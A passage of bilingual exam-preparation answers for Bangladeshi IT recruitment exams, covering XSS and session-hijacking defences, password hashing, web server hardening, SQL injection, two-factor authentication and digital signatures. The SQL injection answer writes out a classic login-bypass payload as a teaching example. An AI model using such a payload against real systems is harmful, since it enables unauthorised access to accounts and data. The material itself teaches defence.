    - Input validation and sanitisation — whitelist acceptable input; for rich text use a maintained sanitiser such as DOMPurify rather than a hand-written filter.
    - Content Security Policy (CSP) — an HTTP header restricting which script sources the browser may execute, which neutralises injected inline script.
    - HttpOnly cookie flag — JavaScript cannot read the session cookie, so even successful XSS cannot steal the session.
    - Secure and SameSite cookie flags for additional protection.
    - Avoid dangerous DOM APIs — use `textContent` instead of `innerHTML`; never use `eval()`.
    - Use a framework with automatic escaping — React, Angular and Vue escape by default.
    - X-XSS-Protection and X-Content-Type-Options headers as legacy browser hardening.
    - Regular security testing — SAST, DAST and penetration testing.
    - Developer training on the rule: never trust input, always encode output.

   XSS কীভাবে কাজ করে
   ![Cross-site scripting: the attacker's script is stored and then executed in other users' browsers](images/xss-attack-gfg.webp)

   ***Cross Site Scripting (XSS)** হলো এমন আক্রমণ যেখানে আক্রমণকারী ওয়েবপেজে দূষিত JavaScript ঢুকিয়ে দেয়, এবং সেটি অন্য ব্যবহারকারীর ব্রাউজারে তাঁরই অধিকারে চলে — ফলে session cookie চুরি, পেজ বিকৃতি বা ভুয়া ফর্ম দেখানো সম্ভব হয়। রক্ষা পাওয়ার উপায় — **output encoding**, whitelist ভিত্তিক input validation, `HttpOnly` cookie, **Content Security Policy**, এবং স্বয়ংক্রিয়ভাবে escape করে এমন template engine ব্যবহার। (Diagram: GeeksforGeeks, "Cross Site Scripting (XSS)".)*

## 20. What is session hijacking and how to encrypt username and password in PHP? *[Bangladesh Bank Assistant Maintenance Engineer 2017 CMPCT 1227-1228 (ET: N/A)]*

Answer:

    (a) Session hijacking
    - An attack in which the attacker takes over an already authenticated session by stealing or predicting the session identifier. No password is needed — possessing the session token IS being the user, as far as the server is concerned.

    How the session ID is obtained
    - Packet sniffing on an unencrypted connection.
    - XSS reading `document.cookie`.
    - Session fixation — forcing a known session ID on the victim before they log in.
    - Predictable session IDs generated by a weak algorithm.
    - Man-in-the-middle interception.

    Prevention
    - HTTPS everywhere, so the cookie can never be sniffed.
    - HttpOnly, Secure and SameSite cookie flags.
    - Regenerate the session ID on login (`session_regenerate_id(true)`), which defeats session fixation.
    - Long, cryptographically random session IDs.
    - Short idle timeouts and re-authentication for sensitive actions.
    - Optionally bind the session to the client IP or user agent.

    (b) Handling username and password in PHP

    Passwords must be HASHED, not encrypted. Encryption is reversible; if the database is stolen along with the key, every password is exposed. Hashing is one-way.

    ```php
    // Registration — hash the password
    $hash = password_hash($password, PASSWORD_DEFAULT);
    // PASSWORD_DEFAULT currently uses bcrypt, and includes a random salt automatically

    // Store $hash in the database (60+ characters)

    // Login — verify
    if (password_verify($enteredPassword, $storedHash)) {
        session_regenerate_id(true);
        $_SESSION['user'] = $username;
        // login successful
    }
    ```

    Why `password_hash()` and not `md5()` or `sha1()`
    - MD5 and SHA-1 are fast, which makes brute-forcing billions of guesses per second feasible on a GPU. They are also broken for collision resistance.
    - `password_hash()` uses bcrypt (or Argon2), which is deliberately SLOW and includes a random salt per password, so identical passwords produce different hashes and rainbow tables are useless.

    Protecting the credentials in transit
    - Always use HTTPS/TLS. Encrypting the password in JavaScript before sending is not a substitute — an attacker who can read the traffic can also read or replace the script.

## 21. What are the important steps to secure a web server? *[Bangladesh Bank Assistant Maintenance Engineer 2017 CMPCT 1228 (ET: N/A)]*

Answer:

    (a) Operating system hardening
    - Install only what is needed; remove unnecessary packages and services.
    - Apply security patches promptly — unpatched servers are the most common breach cause.
    - Disable unused ports and protocols.
    - Rename or disable default accounts; remove guest accounts.
    - Enforce a strong password policy and use SSH keys rather than passwords.

    (b) Web server configuration
    - Run the web server as a non-privileged user, never as root or Administrator.
    - Disable directory listing and remove default sample pages and applications.
    - Hide the version banner (`ServerTokens Prod`, `ServerSignature Off`), so version-specific exploits cannot be targeted easily.
    - Disable unnecessary modules and HTTP methods (TRACE, PUT, DELETE).
    - Set correct file and directory permissions; the web root should not be writable by the web server process.
    - Configure security headers: HSTS, CSP, X-Frame-Options, X-Content-Type-Options.

    (c) Encryption
    - TLS 1.2/1.3 only, with a certificate from a trusted CA.
    - Disable SSLv3, TLS 1.0 and 1.1, and weak ciphers.
    - Redirect all HTTP to HTTPS, and enable HSTS.

    (d) Network protection
    - Place the server in a DMZ, never on the internal LAN.
    - Firewall allowing only ports 80 and 443 inbound.
    - WAF in front of the application.
    - DDoS protection and rate limiting.
    - Restrict administrative access to a management VLAN or through a VPN and bastion host.

    (e) Application security
    - Secure coding practices, input validation, parameterised queries, output encoding.
    - Regular VAPT and dependency scanning for vulnerable libraries.
    - Remove test files, backup files and source control directories (`.git`) from the web root.

    (f) Access control
    - Least privilege, role-based access, MFA for administrative logins, and disabling of unused accounts.

    (g) Monitoring, logging and backup
    - Centralised logging to a SIEM, File Integrity Monitoring on web content, IDS/IPS, and alerting.
    - Regular backups stored off-server, with tested restores.
    - Documented incident response plan.

    (h) Physical and operational
    - Secure data centre access, redundant power and cooling, and change management for every configuration change.

    - Underlying principle: defence in depth plus default deny — remove everything not needed, permit only what is required, and monitor everything that remains.

## 22. Explain the problems with possible solutions- Session hijacking and SQL injection. *[Combined Bank Senior Officer (IT) 31.01.2022]*

Answer: Session hijacking is an attack where a hacker steals or guesses a user's valid session ID and uses it to act as that user. SQL injection is an attack where a hacker puts SQL code into an input field so that the database runs the hacker's command. The main fixes are secure, random session IDs sent only over HTTPS (for hijacking) and parameterized queries (for SQL injection).

(a) Session hijacking

What it is
- After you log in, the server gives your browser a `session ID` (usually in a cookie). For every next request, this ID proves who you are.
- If an attacker gets this ID, the server thinks the attacker is you. No password is needed.

```text
User  --login-->  Server : "here is session ID = 8f3a..."
User  --request + 8f3a-->  Server        (normal)
Attacker steals 8f3a
Attacker --request + 8f3a--> Server      (server thinks it is the user)
```

The problems (how the ID is stolen)
- Session sniffing: the attacker reads the cookie from unencrypted `HTTP` traffic, for example on public Wi-Fi.
- Cross-site scripting (`XSS`): a malicious script on the page reads `document.cookie` and sends it to the attacker.
- Session prediction: the ID is short or follows a pattern, so the attacker can guess it.
- Session fixation: the attacker gives the victim a known ID before login, and the site keeps the same ID after login.
- Man-in-the-middle (`MITM`): the attacker sits between user and server and copies the traffic.

Possible solutions
- Use `HTTPS` (TLS) for the whole site, not just the login page. Add `HSTS`.
- Set cookie flags: `Secure` (sent only over HTTPS), `HttpOnly` (JavaScript cannot read it), `SameSite=Strict` or `Lax`.
- Make session IDs long and random, made by a secure random generator (at least 64 bits of randomness).
- Create a new session ID right after login or any privilege change. This stops session fixation.
- Use timeouts: an idle timeout and an absolute timeout. Destroy the session on the server at logout.
- Stop XSS by encoding output and using a Content Security Policy.

(b) SQL injection

What it is
- The application builds an SQL query by joining user input directly into the query string.
- The attacker types SQL code instead of normal data, and the database runs it.

Example (unsafe code)
```sql
SELECT * FROM users WHERE username = '<input>' AND password = '<input>';
```
If the attacker types `' OR '1'='1' --` as the username, the query becomes:
```sql
SELECT * FROM users WHERE username = '' OR '1'='1' --' AND password = '';
```
`'1'='1'` is always true and `--` comments out the password check, so the attacker logs in without a password.

The problems it causes
- Login bypass without a password.
- Reading secret data (customer accounts, card numbers).
- Changing or deleting data (`UPDATE`, `DROP TABLE`).
- Sometimes full control of the database server.

Possible solutions
- Use parameterized queries (prepared statements). The query shape is fixed first, and user input is sent only as data:
```java
PreparedStatement ps = con.prepareStatement(
    "SELECT * FROM users WHERE username = ? AND password = ?");
ps.setString(1, user);
ps.setString(2, pass);
```
- Use stored procedures that do not build dynamic SQL inside.
- Validate input with an allow-list (for example, only digits for an account number).
- Least privilege: the application's database account gets only the rights it needs, never `admin`/`sa`.
- Do not show raw database errors to users. Use a Web Application Firewall (`WAF`) as an extra layer.

Summary table

| Point | Session hijacking | SQL injection |
|---|---|---|
| Target | The user's session ID | The application's database |
| How | Sniffing, XSS, guessing, fixation, MITM | Malicious SQL typed into input fields |
| Result | Attacker acts as the logged-in user | Data theft, login bypass, data loss |
| Main fix | HTTPS + secure cookie flags + new random ID after login | Parameterized queries + input validation |

Points to note
- `HttpOnly` stops scripts from reading the cookie, but it does not fix XSS itself. Fix XSS too.
- Escaping quotes by hand is not a safe fix for SQL injection. Prepared statements are the main defence.

# Authentication & Access Control (19)

## Two-Factor / Multi-Factor Authentication (9)

### 1. টু-ফ্যাক্টর অথেনটিকেশন এবং ডিজিটাল সিগনেচার দিয়ে ডেটার সুরক্ষা কীভাবে করা হয়? *[Assistant Programmer - Department of Immigration & Passports 15.07.2026 CMPCT 1464 (ET: N/A)]*

Answer:

   (a) How Two-Factor Authentication protects data
   - It protects ACCESS to data by requiring two independent proofs of identity from different categories.
   - Even if an attacker steals the password through phishing or a breach, they still lack the second factor — the physical phone or the fingerprint — so they cannot log in.
   - It defeats the most common attack chain entirely: credential theft followed by account takeover.
   - In banking it also protects individual TRANSACTIONS, since an OTP is required per transfer, not just at login.

   Example
   - A customer logs in with a password (something they know), then enters an OTP sent to their registered mobile (something they have). A stolen password alone achieves nothing.

   (b) How Digital Signature protects data
   - It protects the DATA ITSELF, providing three guarantees:
   - Integrity — the document hash is signed, so any alteration, even a single character, breaks the verification.
   - Authentication — only the holder of the private key could have produced the signature, proving who sent it.
   - Non-repudiation — the signer cannot later deny signing, because nobody else holds that private key.

   How it works
   - Sign: `Signature = Encrypt(Hash(document), sender's private key)`
   - Verify: decrypt the signature with the sender's public key, independently hash the received document, and compare.

   (c) How they complement each other
   - 2FA answers "who is accessing?" — it controls entry.
   - Digital signature answers "is this data genuine and unaltered?" — it protects the content and its origin.
   - A secure system needs both: 2FA stops an impostor logging in, and a digital signature ensures that even an authorised user's instructions cannot be tampered with in transit or later denied.

### 2. Multi-Factor Authentication (MFA) is mandatory in modern banking infrastructure. (a) Define the concept of MFA and explicitly list the three globally recognized categories of authentication factors. *[Combined Bank Officer (IT) 09.05.2026 debug it (ET: N/A)]*

Answer:

   (a) Definition of MFA
   - Multi-Factor Authentication requires a user to present two or more independent credentials from DIFFERENT categories before access is granted.
   - The point is independence: compromising one factor must not compromise the other. Two passwords are not MFA, because both come from the same category.

   (b) The three globally recognised categories

   1. Something you KNOW (knowledge factor)
   - Password, PIN, security question answer, passphrase.
   - Weakness: can be guessed, phished, shoulder-surfed or reused across sites.

   2. Something you HAVE (possession factor)
   - Mobile phone receiving an OTP, hardware token, smart card, security key (YubiKey), authenticator app generating a TOTP.
   - Weakness: can be lost, stolen, or in the case of SMS, intercepted by SIM swap.

   3. Something you ARE (inherence factor)
   - Fingerprint, face recognition, iris scan, voice pattern, retina scan.
   - Weakness: cannot be changed if compromised, and can produce false accept/reject errors.

   Two further factors sometimes listed
   - Somewhere you are (location) — GPS or IP geolocation, used for risk-based authentication.
   - Something you do (behaviour) — typing rhythm, gait, signature dynamics.

   Why MFA is mandatory in banking
   - Passwords alone fail constantly through phishing, reuse and breach. MFA means a stolen password is not sufficient to take over an account.
   - Bangladesh Bank's ICT Security Guideline and PCI DSS both require it for administrative and remote access.
   - Typical banking implementation: password (know) + OTP to registered mobile (have), with fingerprint (are) for app login.

### 3. (a) What is 2-factor authentication? Describe it with an example. *[BPSC (Ministry of Power, Energy & Mineral Resources) Assistant Director (ICT) (CS/CSE) 29.05.2025 CMPCT 1356 (ET: N/A)], [BPSC Workshop Maintenance Engineer (CSE) 2021 CMPCT 796 (ET: N/A)]*

Answer: Two-Factor Authentication (2FA) is a security process requiring exactly two DIFFERENT categories of credential before access is granted. It is the most common form of multi-factor authentication.

   The three factor categories, of which 2FA uses two
   - Something you know — password, PIN.
   - Something you have — mobile phone, hardware token, smart card.
   - Something you are — fingerprint, face, iris.

   Critical rule
   - The two factors must come from DIFFERENT categories. A password plus a security question is NOT 2FA — both are knowledge factors, and both can be phished in a single conversation.

   Example — online banking transfer
   - Step 1 — the customer enters their username and password on the bank's website. *(Factor 1: something you know)*
   - Step 2 — the bank sends a 6-digit OTP to the customer's registered mobile number.
   - Step 3 — the customer enters that OTP. *(Factor 2: something you have — the phone)*
   - Step 4 — only after both succeed is the transfer executed.

   Why this is effective
   - An attacker who has phished the password still cannot log in, because they do not have the customer's physical phone.
   - Conversely, someone who steals the phone still needs the password.

   Other common implementations
   - Gmail: password + Google Authenticator TOTP code.
   - ATM: card (have) + PIN (know) — the oldest widely deployed 2FA.
   - Corporate VPN: password + hardware token.
   - Mobile banking app: PIN + fingerprint.

   Weaknesses to note
   - SMS-based OTP is the weakest form — vulnerable to SIM swap fraud and SS7 interception. An authenticator app or hardware security key is considerably stronger.

### 4. Your bank has an online banking system and this process is performed by sending OTP in mobile or OTP in mail when a customer transfers money from a mobile banking app or online. This is a secured policy. Without this biometric policy, how can you more secure your online banking? Explain your strategy. *[Combined Bank Assistant Maintenance Engineer/ Assistant Engineer (IT) 24.02.2024 CMPCT 306 (ET: BIBM)]*

Answer: SMS/email OTP alone is inadequate — SMS is vulnerable to SIM swap/SS7 interception, and email OTP falls with the account. Without biometrics, security can be strengthened as follows.

   (a) Stronger possession factors
   - Authenticator app TOTP (never transmitted, so it can't be intercepted); push-based approval showing transaction details (so the customer approves a specific transfer, not a relayable code); FIDO2/WebAuthn hardware key (verifies the site's domain, so it's phishing-resistant); transaction signing (OTP derived from amount+beneficiary).

   (b) Device and session controls
   - Device binding/registration for new devices, device fingerprinting, short session timeouts, certificate pinning, and root/jailbreak detection.

   (c) Risk-based (adaptive) authentication
   - Score each transaction on amount, beneficiary history, location, device, time, velocity: low risk → proceed, medium → step-up auth, high → block and call. Highest-value addition, since it applies friction only where warranted.

   (d) Transaction-level controls
   - Cooling-off period for new beneficiaries (defeats most account-takeover fraud), per-transaction/daily limits, dual authorisation above a threshold, and instant debit notifications.

   (e) Backend controls
   - ML-based fraud detection, velocity checks, WAF/rate-limiting/bot detection on login, and SIEM logging with 24/7 monitoring.

   (f) Customer-side measures
   - Awareness campaigns (the bank never asks for an OTP — most fraud is vishing, not technical), and self-service controls to disable transfers or lock the card.

   - If only three could be added: risk-based authentication, beneficiary cooling-off, and push-based approval replacing SMS OTP.

### 5. (b) How do you define 2 factor authentication? Give example. *[BPSC (Multiple Ministry) Assistant Programmer (CSE) 19.07.2023 CMPCT 486 (ET: N/A)]*

Answer: Two-Factor Authentication is a security mechanism that grants access only after the user successfully presents two pieces of evidence from two DIFFERENT categories of authentication factor.

   The three categories
   - Knowledge — something you know: password, PIN.
   - Possession — something you have: phone, token, smart card.
   - Inherence — something you are: fingerprint, face, iris.

   The defining rule
   - The two factors must be from different categories. Password + security question is not 2FA, because both are knowledge and both fall to a single phishing call.

   Examples

   | System | Factor 1 (know) | Factor 2 |
   |---|---|---|
   | ATM withdrawal | PIN | The physical card (have) |
   | Online banking | Password | OTP to registered mobile (have) |
   | Gmail | Password | Authenticator app code (have) |
   | Mobile banking app | App PIN | Fingerprint (are) |
   | Corporate VPN | Domain password | Hardware token (have) |

   Worked example — bKash transfer
   - The customer opens the app and enters their PIN — factor 1, knowledge.
   - The transaction is authorised only from the registered SIM on the registered device — factor 2, possession.
   - Someone who learns the PIN cannot use it from their own phone; someone who steals the phone does not know the PIN.

   Benefit
   - Even if the password database of a service is breached entirely, accounts protected by 2FA remain secure, because the stolen passwords alone are not enough to log in.

### 6. How to work two factor authentication? *[Mongla Port Authority Assistant Programmer 2023 CMPCT 574 (ET: N/A)]*

Answer: 2FA works by requiring the user to prove identity twice, using two credentials from different categories.

   Step-by-step working
   ```
   TWO-FACTOR AUTHENTICATION (2FA)

   FACTOR 1 - something you KNOW
       User enters username + password
                 |
                 v
          password correct?  --- no ---> ACCESS DENIED
                 | yes
                 v
   FACTOR 2 - something you HAVE (or ARE)
       Server generates a one-time code (OTP), valid ~30-60 seconds,
       and sends it to the registered phone / authenticator app
                 |
       User enters the OTP
                 |
                 v
          OTP correct and not expired?  --- no ---> ACCESS DENIED
                 | yes
                 v
             ACCESS GRANTED

   The three categories of factor
     KNOW  - password, PIN, security question
     HAVE  - phone (SMS OTP), authenticator app (TOTP), hardware key (FIDO2)
     ARE   - fingerprint, face, iris

   2FA must use TWO DIFFERENT categories. A password plus a security question
   is still one factor, because both are things you know.
   ```

   - Step 1 — the user submits the first factor, usually username and password (something they know).
   - Step 2 — the server verifies it. Failure ends the process here.
   - Step 3 — the server issues a second challenge tied to something the user HAS.
   - Step 4 — the code arrives by SMS or push, or is generated locally by an authenticator app.
   - Step 5 — the user enters it within a short validity window, usually 30 to 60 seconds.
   - Step 6 — the server verifies it and grants access.

   How TOTP works internally
   - The server and the app share a secret key, established once at setup by scanning a QR code.
   - Both compute `HMAC(secret, current 30-second time window)` and take six digits from the result.
   - Because both sides derive the same code independently from the shared secret and the clock, no code is ever transmitted — which is exactly why TOTP resists interception, unlike SMS.

   Why it is secure
   - An attacker with only the password cannot pass step 3; an attacker with only the phone cannot pass step 1.

   Weakest form to avoid where possible
   - SMS OTP — vulnerable to SIM swap fraud and SS7 network interception. Authenticator apps and FIDO2 hardware keys are considerably stronger.

### 7. (খ) Authentication বলতে কি বুঝায়? Two Factor Authenticating কি? উদাহরণসহ ব্যাখ্যা করুন। *[BPSC Assistant Programmer (ICT Ministry) 2021 CMPCT 769 (ET: N/A)]*

Answer:

    (a) Authentication
    - The process of verifying that a user, device or system genuinely is who or what it claims to be, before granting access.
    - It answers the question "Who are you?".

    Related but distinct terms
    - Identification — claiming an identity, such as entering a username.
    - Authentication — proving that claim, such as entering the password.
    - Authorisation — deciding what the authenticated user is permitted to do.
    - Accounting / auditing — recording what they actually did.

    Authentication methods
    - Password and PIN, OTP, biometrics, smart cards, digital certificates, security tokens.

    (b) Two-Factor Authentication
    - Requiring two credentials from two DIFFERENT categories: something you know, something you have, something you are.
    - The categories must differ — a password plus a security question is not 2FA, since both are knowledge factors.

    Example — internet banking
    - Factor 1: the customer enters their password (something they know).
    - Factor 2: the bank sends a 6-digit OTP to the registered mobile, and the customer enters it (something they have).
    - Access is granted only when both succeed.

    Second example — ATM
    - The card is something you have; the PIN is something you know. This is the oldest and most familiar 2FA in daily life.

    Why it matters
    - Passwords are routinely stolen through phishing, reuse and data breaches. 2FA ensures that a stolen password alone is worthless to the attacker.

### 8. What do you mean by two factor authentication? Explain with example. *[BTRC Assistant Director (Technical) 2019 CMPCT 1147-1148 (ET: N/A)]*

Answer: Two-Factor Authentication means verifying a user's identity using two independent credentials drawn from two DIFFERENT categories of authentication factor, so that compromising one does not grant access.

    The three categories
    - Something you know — password, PIN, passphrase.
    - Something you have — mobile phone, hardware token, smart card, security key.
    - Something you are — fingerprint, face, iris, voice.

    Example 1 — mobile banking transfer
    - The customer opens the app and enters the PIN. *(know)*
    - The bank sends an OTP to the registered mobile number; the customer enters it. *(have)*
    - Only then is the transfer executed.
    - An attacker who phished the PIN cannot complete the transfer without the physical phone.

    Example 2 — ATM withdrawal
    - Insert the card *(have)*, enter the PIN *(know)*. A stolen card without the PIN, or a known PIN without the card, is useless.

    Example 3 — corporate email
    - Password *(know)* plus a code from Microsoft Authenticator *(have)*.

    Why organisations mandate it
    - Passwords fail constantly through phishing, reuse across sites, and large-scale breaches. 2FA means a leaked password database does not translate into account takeover.
    - Both PCI DSS and the Bangladesh Bank ICT Security Guideline require MFA for administrative and remote access.

    Practical caution
    - SMS OTP is the weakest second factor, being vulnerable to SIM swap and SS7 interception. An authenticator app, push approval, or a FIDO2 hardware key provides substantially stronger protection.

### 9. Real Example of two factor authentication. *[Bangladesh Hi-Tech Park Authority (BHTPA) Assistant Programmer 01.10.2019 (ET: BUET)]*

Answer: `Two-factor authentication` (2FA) means you must prove who you are with **two different kinds of evidence** before you get in. The three kinds (factors) are:
- **Something you know** — password, PIN
- **Something you have** — bank card, mobile phone, hardware security key
- **Something you are** — fingerprint, face

The two proofs must come from **different** factors. A password plus a second password is not 2FA, because both are "something you know".

Real examples of two-factor authentication

| Real-life situation | Factor 1 | Factor 2 |
|---|---|---|
| Withdrawing money from an ATM | ATM card *(have)* | PIN *(know)* |
| Online banking / bKash transfer | Password or PIN *(know)* | OTP sent by SMS to the registered phone *(have)* |
| Gmail or Facebook login with 2-step verification | Password *(know)* | Code from Google Authenticator or a "Yes, it's me" prompt on the phone *(have)* |
| Card payment on a shopping site | Card details *(have)* | OTP from the bank (3-D Secure) *(have the phone)* |
| Office laptop or phone login | Password *(know)* | Fingerprint or face scan *(are)* |

How an OTP-based login flows
```
   User types username + password      (factor 1: know)
              |
              v
   Server checks password  --wrong-->  access denied
              | correct
              v
   Server sends a 6-digit OTP to the registered phone
              |
              v
   User types the OTP                  (factor 2: have)
              |
              v
   OTP correct and not expired  -->  access granted
```

Why it helps: if a hacker steals your password by phishing, they still cannot log in, because they do not have your phone or your card.

Points to note
- SMS OTP is the weakest common second factor, because of SIM-swap fraud. An authenticator app or a hardware security key (FIDO2) is safer.
- When the question asks for "real examples", the ATM card + PIN example is the classic one — always include it.

## Digital Signatures & Certificates (7)

### 1. What is Public Key Infrastructure (PKI)? Explain Digital Signature and Digital Certificate, and describe the working process of a Certificate Authority (CA). *[Combined Bank Assistant Engineer (IT) 28.11.2026 (ET: CTI)]*

   Answer: `Public Key Infrastructure (PKI)` is the complete framework of hardware, software, policies, and trusted authorities used to create, manage, distribute, and revoke digital certificates. It solves a core problem in public-key cryptography: **how do you trust that a public key really belongs to the person or bank it claims?**

   ![Flow diagram of a digital signature where a message is hashed and signed with a private key, then verified with a public key](images/digital-signature-gfg.webp)

   *How a digital signature proves authenticity and integrity. (Diagram: GeeksforGeeks, "Digital Signatures".)*

   Digital Signature vs Digital Certificate
   - **Digital Signature:** A cryptographic stamp attached to a message or file. The sender creates a `hash` (fixed-length fingerprint) of the data and encrypts that hash with their **private key**. The receiver decrypts it with the sender's **public key** and compares hashes. This proves **authenticity**, **integrity** (not altered), and **non-repudiation** (sender cannot deny sending it).
   - **Digital Certificate:** An electronic ID card (usually `X.509` format) that binds an organization's identity (like `www.bank.com`) to its **public key**. It contains the domain/owner name, public key, validity dates, issuer name, and the CA's digital signature.

   Working Process of a Certificate Authority (CA)
   A `Certificate Authority (CA)` (such as DigiCert or Let's Encrypt) is a trusted third party that issues certificates:
   - **1. Key & CSR Creation:** The bank server generates a public/private key pair and sends a `Certificate Signing Request (CSR)` with its public key and identity details to the CA.
   - **2. Identity Verification:** The CA (often via a Registration Authority) verifies that the applicant truly owns the domain or organization.
   - **3. Certificate Issuance:** The CA packages the identity and public key into an `X.509 Digital Certificate` and signs it with the **CA's private key**.
   - **4. Browser Verification:** When a customer visits the bank's website, the browser checks the certificate's signature using the CA's pre-installed public key and trusts the connection (and checks `CRL`/`OCSP` to ensure it is not revoked).

### 2. ডিজিটাল সিগনেচার (Digital Signature) কী? এর কার্যকারিতা ব্যাখ্যা করুন। *[Assistant Programmer - Department of Immigration & Passports 15.07.2026 CMPCT 1464 (ET: N/A)]*

Answer: A digital signature is a cryptographic value attached to an electronic document that proves who created it and that it has not been altered since. It is created by hashing the document and encrypting that hash with the signer's private key.

   How it works
   ![Creating and verifying a digital signature: the document is hashed into a digest, the digest is encrypted with the sender's private key to form the signature, and the receiver verifies it by decrypting the signature with the sender's public key and comparing it with a fresh hash of the document](images/digital-signature-gfg.webp)

   *A digital signature gives three things at once: **authentication** (only the holder of the private key could have made it), **integrity** (any change to the document alters the hash) and **non-repudiation** (the sender cannot later deny signing it). (Diagram: GeeksforGeeks, "Digital Signatures and Certificates".)*

   Effectiveness — the three guarantees it provides
   - Authentication — proves the identity of the signer, since only their private key could produce that signature.
   - Integrity — any change to the document produces a completely different hash (the avalanche effect), so tampering is detected immediately.
   - Non-repudiation — the signer cannot deny having signed. This is legally the most valuable property, and it is what a scanned handwritten signature cannot provide.

   Additional benefits
   - Speed — signing and transmission take seconds instead of days by courier.
   - Cost saving — no paper, printing, postage or physical archive.
   - Legal validity — recognised under the ICT Act 2006 in Bangladesh, administered by the Controller of Certifying Authorities.
   - Verifiability by anyone holding the public key, with no need to contact the signer.

   Where it is used
   - SSL/TLS certificates securing every HTTPS site, signed software updates, e-GP and e-tendering, income tax and VAT returns, banking instructions, and blockchain transactions.

   - Important distinction: a digital signature is a cryptographic construct that can be mathematically verified. An "electronic signature" such as a scanned image of a handwritten signature is neither unique nor verifiable, and can simply be copied onto another document.

### 3. Difference between Digital signature and Digital certificate. *[Sonali & Janata Bank Officer (IT) 14.10.2023 CMPCT 527 (ET: MIST)]*

Answer:

   | Point | Digital Signature | Digital Certificate |
   |---|---|---|
   | What it is | A cryptographic value attached to a document | An electronic document binding a public key to an identity |
   | Purpose | Prove who signed a document and that it is unaltered | Prove that a public key genuinely belongs to a named entity |
   | Created by | The sender, using their own private key | A Certificate Authority (CA) |
   | Contains | An encrypted hash of the document | Owner name, public key, CA name, validity period, serial number, CA's signature |
   | Standard | RSA, DSA, ECDSA | X.509 |
   | Provides | Authentication, integrity, non-repudiation | Trust and identity binding |
   | Validity | Tied to one specific document | Valid for a period, typically 1-3 years |
   | Analogy | A signature on a letter | A passport proving who you are |

   How they work together
   - A digital signature is only meaningful if the verifier trusts the public key used to check it.
   - The digital certificate is what supplies that trust: it is issued by a trusted CA and itself carries the CA's signature, confirming that this public key really belongs to the named person or server.
   - In HTTPS: the server presents its certificate (proving identity), and uses its private key to create signatures during the TLS handshake (proving it actually holds the matching private key).

   - In short: the certificate establishes WHO owns a key; the signature proves that the key's owner produced this particular document.

   Signature against certificate
   ![The digital signature process, hashing a message and encrypting the hash with the signer's private key](images/digital-signature-gfg.webp)

   *A **digital signature** is produced **by the sender** for **one document**, and proves who sent that document and that it is unchanged. A **digital certificate** is issued **by a Certification Authority** to **a person or server**, and binds a public key to a verified identity. The signature is the act; the certificate is the identity document that lets you trust the public key used to check it. (Diagram: GeeksforGeeks, "Digital Signatures".)*

### 4. What is digital signature? Where is it used? *[BPSC (Ministry of Home Affairs) Assistant Engineer 17.05.2022 CMPCT 635 (ET: N/A)]*

Answer:

    (a) Digital signature
    - A cryptographic value attached to an electronic document, created by hashing the document and encrypting that hash with the signer's private key. It proves who signed the document and that it has not been altered.
    - It provides three guarantees: authentication, integrity and non-repudiation.

    Working
    - Sign: `Signature = Encrypt(Hash(document), private key)`
    - Verify: decrypt the signature with the signer's public key, hash the received document independently, and compare the two.

    (b) Where it is used

    Internet security
    - SSL/TLS certificates — every HTTPS website relies on digitally signed certificates.
    - Code signing — Windows, Android and macOS verify the signature of software before installing, so malware cannot masquerade as a legitimate update.
    - Signed email (S/MIME, PGP).

    Government and legal
    - e-GP electronic tendering in Bangladesh — bids are digitally signed.
    - Income tax and VAT return filing.
    - Digitally signed government circulars and notifications.
    - Legally valid under the ICT Act 2006, with certificates issued by licensed Certifying Authorities under the CCA.

    Banking and finance
    - Payment instructions and fund transfer authorisation.
    - Inter-bank messaging (SWIFT).
    - Digitally signed statements and contracts.

    Other
    - Blockchain — every cryptocurrency transaction is a digital signature.
    - E-passports and national ID chips.
    - Document management systems and digital contracts.

   What signing proves
   ![A digital signature created by hashing the document and encrypting the hash with the signer's private key, and verified with the signer's public key](images/digital-signature-gfg.webp)

   *A digital signature is the electronic equivalent of a handwritten signature, but stronger: it also proves the document has not changed since it was signed. Used for signing software releases, e-tender and e-filing submissions, email (S/MIME, PGP), TLS certificates issued by a CA, legal contracts, and bank transaction authorisation. (Diagram: GeeksforGeeks, "Digital Signatures".)*

### 5. What is a digital signature? Describe its role in digital security? *[BPSC (Ministry of Agriculture) Assistant Programmer 15.02.2022 CMPCT 679 (ET: N/A)]*

Answer:

    (a) Digital signature
    - A mathematical scheme for verifying the authenticity and integrity of a digital message or document. The signer hashes the content and encrypts the hash with their private key; anyone can verify it with the corresponding public key.

    (b) Role in digital security

    1. Authentication
    - Proves the identity of the sender. Since only the signer holds the private key, a valid signature could only have been produced by them. This prevents impersonation.

    2. Integrity
    - Any modification to the document, however small, produces an entirely different hash. The verification then fails, so tampering is detected with certainty rather than suspicion.

    3. Non-repudiation
    - The signer cannot later deny having signed, because nobody else possesses that private key. This is what makes digital contracts and payment instructions legally enforceable, and it is a property that no physical measure provides as strongly.

    4. Trust in an untrusted medium
    - The internet is an open network where anyone can claim to be anyone. Digital signatures, combined with certificates from a trusted CA, are what allow a browser to be confident it is really talking to the bank.

    5. Software supply chain protection
    - Code signing means an operating system will refuse to install an update whose signature does not verify, blocking a major malware distribution route.

    6. Enabling paperless processes
    - E-tendering, tax filing, digital contracts and e-governance all depend on it. Without non-repudiation, none of these could replace paper.

    - Limitation worth stating: a digital signature proves who holds the private key, not who was physically at the keyboard. Protecting the private key — in an HSM, smart card or secure enclave — is therefore essential to the whole scheme.

   Its role in security
   ![The creation and verification of a digital signature using the sender's private and public keys](images/digital-signature-gfg.webp)

   *Its role is to supply the three properties encryption alone does not: **authentication** (who sent it), **integrity** (that it was not altered), and **non-repudiation** (the sender cannot deny it). Encryption hides the message; the signature vouches for it. (Diagram: GeeksforGeeks, "Digital Signatures".)*

### 6. What is Digital signature? Explain shortly. *[Microcredit Regulatory Authority (MRA) Assistant Maintenance Engineer 2022 CMPCT 718 (ET: N/A)]*

Answer: A digital signature is an electronic, cryptographic value attached to a document that proves who created it and that it has not been changed since signing.

    How it works
    - The sender computes a hash of the document, then encrypts that hash with their private key. The result is the signature.
    - The receiver decrypts the signature with the sender's public key to recover the hash, hashes the received document independently, and compares the two values.
    - A match confirms both the sender's identity and the document's integrity.

    What it guarantees
    - Authentication — confirms who signed.
    - Integrity — confirms nothing was altered.
    - Non-repudiation — the signer cannot deny signing.

    Algorithms
    - RSA, DSA, ECDSA, combined with a hash function such as SHA-256.

    Uses
    - SSL/TLS certificates, signed software updates, e-tendering, tax returns, banking instructions, and blockchain transactions.

    - It is legally recognised in Bangladesh under the ICT Act 2006, and it is fundamentally different from a scanned image of a handwritten signature, which can simply be copied onto any document.

   The signature in short
